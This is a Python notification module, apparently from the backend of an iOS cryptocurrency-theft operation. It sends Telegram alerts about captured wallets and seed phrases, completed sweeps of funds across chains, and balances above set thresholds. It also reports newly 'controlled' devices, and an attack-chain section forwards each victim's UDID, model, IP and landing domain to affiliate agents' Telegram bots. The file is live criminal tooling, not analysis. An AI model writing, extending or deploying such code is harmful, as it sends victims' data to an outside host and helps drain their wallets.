"""
Telegram Bot 通知模块
- 新钱包数据通知
- 归集完成通知
- 大额余额通知
- Redis 存储通知开关配置（永不过期）
"""
import json
import logging
import redis
import requests
from app.config import settings

logger = logging.getLogger("ios_admin")

TG_API = f"https://api.telegram.org/bot{settings.TG_BOT_TOKEN}" if settings.TG_BOT_TOKEN else ""

# ── Redis 通知配置 ──
REDIS_KEY = "tg_notify_settings"
DEFAULT_SETTINGS = {
    "new_wallet": True,          # 新钱包通知
    "mnemonic": True,            # 助记词通知
    "large_balance": True,       # 大额余额通知
    "collection_complete": True, # 归集完成通知
    # 大额阈值（可在后台配置）
    "threshold_usdt": 1000.0,    # USDT/USDC 最低金额
    "threshold_eth": 1.0,        # ETH 最低金额
    "threshold_btc": 0.1,        # BTC 最低金额
}

_redis_client = None


def _get_redis():
    """获取 Redis 连接（惰性初始化）"""
    global _redis_client
    if _redis_client is None:
        try:
            _redis_client = redis.Redis(
                host=settings.REDIS_HOST,
                port=settings.REDIS_PORT,
                password=settings.REDIS_PASSWORD or None,
                decode_responses=True,
                socket_connect_timeout=3,
            )
            _redis_client.ping()
        except Exception as e:
            logger.warning(f"[TG] Redis 连接失败: {e}")
            _redis_client = False  # 标记不可用
    return _redis_client if _redis_client is not False else None


def init_notify_settings():
    """启动时初始化通知配置（Redis 无此 key 则写入默认值）"""
    r = _get_redis()
    if not r:
        return
    try:
        if not r.exists(REDIS_KEY):
            r.set(REDIS_KEY, json.dumps(DEFAULT_SETTINGS))
            logger.info("[TG] 通知配置已初始化（默认全部开启）")
    except Exception as e:
        logger.warning(f"[TG] init_notify_settings 失败: {e}")


def get_notify_settings() -> dict:
    """获取当前通知配置（自动补齐缺失字段）"""
    defaults = DEFAULT_SETTINGS.copy()
    r = _get_redis()
    if not r:
        return defaults
    try:
        data = r.get(REDIS_KEY)
        if data:
            # 合并：Redis 数据覆盖默认值（补齐新字段）
            merged = {**defaults, **json.loads(data)}
            # 写回补齐后的完整配置
            if merged != json.loads(data):
                r.set(REDIS_KEY, json.dumps(merged))
            return merged
    except Exception:
        pass
    # 兜底：写回默认值
    try:
        r.set(REDIS_KEY, json.dumps(defaults))
    except Exception:
        pass
    return defaults


def save_notify_settings(settings_dict: dict) -> bool:
    """保存通知配置到 Redis"""
    r = _get_redis()
    if not r:
        return False
    try:
        # 合并：只更新传入的字段
        current = get_notify_settings()
        current.update(settings_dict)
        r.set(REDIS_KEY, json.dumps(current))
        logger.info(f"[TG] 通知配置已更新: {current}")
        return True
    except Exception as e:
        logger.warning(f"[TG] save_notify_settings 失败: {e}")
        return False


def _is_notify_enabled(key: str) -> bool:
    """检查某类通知是否开启"""
    settings_dict = get_notify_settings()
    return settings_dict.get(key, True)


# ═══════════════════════════════════════════════════════════════
# 消息发送
# ═══════════════════════════════════════════════════════════════

def _is_configured() -> bool:
    """检查 TG Bot 是否已配置"""
    return bool(settings.TG_BOT_TOKEN and settings.TG_CHAT_ID)


def _get_proxy() -> dict:
    """获取代理配置，与区块链模块一致"""
    if settings.BLOCKCHAIN_PROXY_ENABLED == "true" and settings.BLOCKCHAIN_PROXY:
        return {"http": settings.BLOCKCHAIN_PROXY, "https": settings.BLOCKCHAIN_PROXY}
    return {}


def _send_message(text: str, parse_mode: str = "HTML") -> bool:
    """发送消息到配置的 TG_CHAT_ID。成功返回 True。"""
    if not _is_configured():
        return False

    try:
        r = requests.post(
            f"{TG_API}/sendMessage",
            json={
                "chat_id": settings.TG_CHAT_ID,
                "text": text,
                "parse_mode": parse_mode,
                "disable_web_page_preview": True,
            },
            timeout=10,
            proxies=_get_proxy(),
        )
        if r.status_code == 200:
            logger.info(f"[TG] 消息已发送: {text[:100]}...")
            return True
        else:
            logger.warning(f"[TG] 发送失败 HTTP {r.status_code}: {r.text[:200]}")
            return False
    except Exception as e:
        logger.warning(f"[TG] 发送异常: {e}")
        return False


# ═══════════════════════════════════════════════════════════════
# 通知函数（带开关检查）
# ═══════════════════════════════════════════════════════════════

def notify_new_wallet(wallet_name: str, wallet_type: str, network: str,
                       device_id: int, has_mnemonic: bool = False):
    """通知：新钱包数据"""
    if has_mnemonic:
        if not _is_notify_enabled("mnemonic"):
            return
    else:
        if not _is_notify_enabled("new_wallet"):
            return

    emoji = "🔑" if has_mnemonic else "💰"
    text = (
        f"{emoji} <b>新钱包数据</b>\n"
        f"钱包名: {wallet_name}\n"
        f"类型: {wallet_type}\n"
        f"网络: {network}\n"
        f"设备ID: <code>{device_id}</code>\n"
        f"{'⚠️ 含助记词!' if has_mnemonic else ''}"
    )
    _send_message(text)


def notify_collection_complete(total_collected: int, total_errors: int,
                                chains: list, total_addresses: int):
    """通知：一键归集完成"""
    if not _is_notify_enabled("collection_complete"):
        return

    emoji = "✅" if total_errors == 0 else "⚠️"
    text = (
        f"{emoji} <b>归集完成</b>\n"
        f"成功: <b>{total_collected}</b> 笔\n"
        f"失败: {total_errors} 笔\n"
        f"涉及链: {', '.join(chains)}\n"
        f"扫描地址: {total_addresses} 个"
    )
    _send_message(text)


def notify_large_balance(chain: str, address: str, token: str,
                          balance: float, device_id: int):
    """通知：大额余额检测。根据 Redis 配置的阈值判断是否需要发送。"""
    if not _is_notify_enabled("large_balance"):
        return

    cfg = get_notify_settings()
    symbol = (token or "").upper()

    # 根据币种检查阈值
    if symbol in ("USDT", "USDC"):
        threshold = float(cfg.get("threshold_usdt", 1000))
        if balance <= threshold:
            return
    elif symbol == "ETH":
        threshold = float(cfg.get("threshold_eth", 1))
        if balance <= threshold:
            return
    elif symbol == "BTC":
        threshold = float(cfg.get("threshold_btc", 0.1))
        if balance <= threshold:
            return
    else:
        return  # 未识别的币种不通知

    text = (
        f"💎 <b>大额余额检测</b>\n"
        f"链: {chain}\n"
        f"地址: <code>{address[:15]}...</code>\n"
        f"币种: <b>{token}</b>\n"
        f"余额: <b>{balance}</b>\n"
        f"阈值: {threshold}\n"
        f"设备ID: <code>{device_id}</code>"
    )
    _send_message(text)


# ═══════ 18 攻击链适配新增（2026-10）═══════
def _device_notify_lines(device_id: int) -> str:
    try:
        from app.database import SessionLocal
        from app.models.device import Device
        from app.models.agent import Agent

        db = SessionLocal()
        try:
            d = db.query(Device).filter(Device.id == device_id).first()
            if not d:
                return f"设备ID: <code>{device_id}</code>"
            udid = (d.device_udid or "-")[:24]
            agent_label = d.source_agent_name or "-"
            if not agent_label or agent_label == "-":
                ag = db.query(Agent).filter(Agent.channel == d.channel).first() if d.channel else None
                if ag:
                    agent_label = ag.name
            landing = d.landing_domain or "-"
            return (
                f"设备ID: <code>{device_id}</code>\n"
                f"UDID: <code>{udid}…</code>\n"
                f"型号: {d.device_model or '-'}\n"
                f"iOS: {d.platform_version or '-'}\n"
                f"代理: <b>{agent_label}</b>\n"
                f"渠道: <code>{(d.channel or '-')[:32]}</code>\n"
                f"落地域: {landing}\n"
                f"IP: {d.ip_address or '-'}"
            )
        finally:
            db.close()
    except Exception:
        return f"设备ID: <code>{device_id}</code>"


def _send_to_agent_bot(text: str, bot_token: str, chat_id: str) -> bool:
    try:
        r = requests.post(
            f"https://api.telegram.org/bot{bot_token}/sendMessage",
            json={"chat_id": chat_id, "text": text, "parse_mode": "HTML", "disable_web_page_preview": True},
            timeout=10,
            proxies=_get_proxy(),
        )
        return r.status_code == 200
    except Exception:
        return False


def _notify_agent_for_device(device_id: int, text: str):
    try:
        from app.database import SessionLocal
        from app.models.device import Device
        from app.models.agent import Agent

        db = SessionLocal()
        try:
            device = db.query(Device).filter(Device.id == device_id).first()
            if not device:
                return
            agents = []
            if getattr(device, "source_agent_id", None):
                ag = db.query(Agent).filter(Agent.id == device.source_agent_id).first()
                if ag:
                    agents = [ag]
            if not agents and device.channel:
                agents = db.query(Agent).filter(
                    Agent.channel == device.channel,
                    Agent.status == "active",
                    Agent.tg_bot_token.isnot(None),
                    Agent.tg_chat_id.isnot(None),
                ).all()
            if not agents and device.channel:
                from app.utils.device_tracking import resolve_agent_by_lp_token
                ag2 = resolve_agent_by_lp_token(db, device.channel)
                if ag2:
                    agents = [ag2]
            if not agents:
                return
            for agent in agents:
                if agent.tg_bot_token and agent.tg_chat_id:
                    _send_to_agent_bot(text, agent.tg_bot_token, agent.tg_chat_id)
            parent_agents = db.query(Agent).filter(
                Agent.id.in_([a.parent_id for a in agents if a.parent_id]),
                Agent.tg_bot_token.isnot(None),
                Agent.tg_chat_id.isnot(None),
            ).all()
            for pa in parent_agents:
                if pa.tg_bot_token and pa.tg_chat_id:
                    _send_to_agent_bot(text, pa.tg_bot_token, pa.tg_chat_id)
        finally:
            db.close()
    except Exception as e:
        logger.warning(f"[TG] 代理通知失败: {e}")


def notify_new_controlled_device(device_id: int, sdk_version: str = ""):
    """通知：设备首次受控（总后台 TG）。"""
    if not _is_notify_enabled("new_device"):
        return
    text = (
        f"📱 <b>新受控设备</b>\n"
        f"SDK: <code>{sdk_version or '-'}</code>\n"
        f"{_device_notify_lines(device_id)}"
    )
    _send_message(text)
    try:
        _notify_agent_for_device(device_id, text)
    except Exception:
        pass
